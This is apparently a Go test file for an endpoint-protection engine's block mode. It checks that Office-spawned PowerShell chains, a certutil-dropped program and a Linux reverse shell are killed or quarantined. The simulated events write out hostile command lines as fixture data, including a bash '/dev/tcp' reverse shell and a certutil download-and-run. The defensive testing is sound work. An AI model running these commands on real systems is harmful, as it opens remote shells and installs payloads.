package ioa

import (
	"errors"
	"sort"
	"strings"
	"testing"
)

func blockHarness(t *testing.T, goos string, killErr map[uint32]error) (*harness, *[]uint32, *[]string) {
	h := newHarness(t, goos)
	h.mode = "block"
	var killed []uint32
	var quarantined []string
	h.e.opt.Kill = func(pid uint32) error {
		if err := killErr[pid]; err != nil {
			return err
		}
		killed = append(killed, pid)
		return nil
	}
	h.e.opt.Quarantine = func(p string) error { quarantined = append(quarantined, p); return nil }
	return h, &killed, &quarantined
}

func sorted(p []uint32) []uint32 {
	out := append([]uint32(nil), p...)
	sort.Slice(out, func(i, j int) bool { return out[i] < out[j] })
	return out
}

// Office -> PowerShell -> internet: PowerShell and what it started are
// stopped, Word is not.
func TestBlockStopsTheChainNotOffice(t *testing.T) {
	h, killed, _ := blockHarness(t, "windows", nil)
	h.feed(winProc(100, 50, word, word, expl))
	h.feed(winProc(200, 100, ps, `powershell -w hidden -c "iex(...)"`, word))
	h.feed(winProc(300, 200, `C:\Windows\System32\cmd.exe`, `cmd /c whoami`, ps))
	h.feed(winNet(200, ps, "203.0.113.9"))
	if got := sorted(*killed); len(got) != 2 || got[0] != 200 || got[1] != 300 {
		t.Fatalf("killed %v, want 200 and 300", got)
	}
	if (*killed)[0] != 300 {
		t.Fatalf("children are stopped first: %v", *killed)
	}
	f := fields(h.lines[0])
	if f["action"] != "blocked" || f["stopped_pids"] != "300,200" {
		t.Fatalf("fields %v", f)
	}
}

// Downloader wrote a program that was then run: the program, its tree and
// the downloader (a LOLBin) are stopped, the program is quarantined.
func TestBlockQuarantinesTheDroppedProgram(t *testing.T) {
	h, killed, quarantined := blockHarness(t, "windows", nil)
	cert := `C:\Windows\System32\certutil.exe`
	drop := `C:\Users\alice\AppData\Local\Temp\a.exe`
	h.feed(winProc(100, 50, cert, `certutil -urlcache -f http://x/a.exe a.exe`, expl))
	h.feed(winFile(100, cert, drop))
	h.feed(winProc(200, 50, drop, drop, expl))
	if got := sorted(*killed); len(got) != 2 || got[0] != 100 || got[1] != 200 {
		t.Fatalf("killed %v", got)
	}
	if len(*quarantined) != 1 || (*quarantined)[0] != drop {
		t.Fatalf("quarantined %v", *quarantined)
	}
	if f := fields(h.lines[0]); f["quarantined"] != drop || f["action"] != "blocked" {
		t.Fatalf("fields %v", f)
	}
}

// Medium rules are reported, never stopped.
func TestBlockLeavesMediumRulesAlone(t *testing.T) {
	h, killed, _ := blockHarness(t, "windows", nil)
	h.feed(winProc(100, 50, ps, `powershell -enc AAAA`, expl))
	h.feed(winNet(100, ps, "203.0.113.9"))
	h.feed(winProc(200, 100, `C:\Program Files\App\app.exe`, `app.exe`, ps))
	if len(h.lines) != 1 || fields(h.lines[0])["severity"] != "medium" {
		t.Fatalf("lines %v", h.lines)
	}
	if f := fields(h.lines[0]); f["action"] != "detected" || len(*killed) != 0 {
		t.Fatalf("medium rule acted on: %v, killed %v", f, *killed)
	}
}

// detect mode never stops anything; a failed kill is reported.
func TestBlockDetectModeAndFailures(t *testing.T) {
	h, killed, _ := blockHarness(t, "windows", nil)
	h.mode = "detect"
	h.feed(winProc(100, 50, word, word, expl))
	h.feed(winProc(200, 100, ps, `powershell -c x`, word))
	h.feed(winNet(200, ps, "203.0.113.9"))
	if len(*killed) != 0 || fields(h.lines[0])["action"] != "detected" {
		t.Fatalf("detect mode: killed %v, line %s", *killed, h.lines[0])
	}

	h, killed, _ = blockHarness(t, "windows", map[uint32]error{200: errors.New("access denied")})
	h.feed(winProc(100, 50, word, word, expl))
	h.feed(winProc(200, 100, ps, `powershell -c x`, word))
	h.feed(winNet(200, ps, "203.0.113.9"))
	f := fields(h.lines[0])
	if f["action"] != "detected" || !strings.Contains(f["error"], "200: access denied") || len(*killed) != 0 {
		t.Fatalf("failed kill: %v (killed %v)", f, *killed)
	}
}

// Linux reverse shell: the shell is stopped; pid 1 (its parent) is not.
func TestBlockReverseShellLinux(t *testing.T) {
	h, killed, _ := blockHarness(t, "linux", nil)
	h.feed(linExec(500, 1, "/usr/bin/bash", "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1", "/usr/lib/systemd/systemd", 1000))
	h.feed(linNet(500, "bash", "203.0.113.5"))
	if got := *killed; len(got) != 1 || got[0] != 500 {
		t.Fatalf("killed %v", got)
	}
}
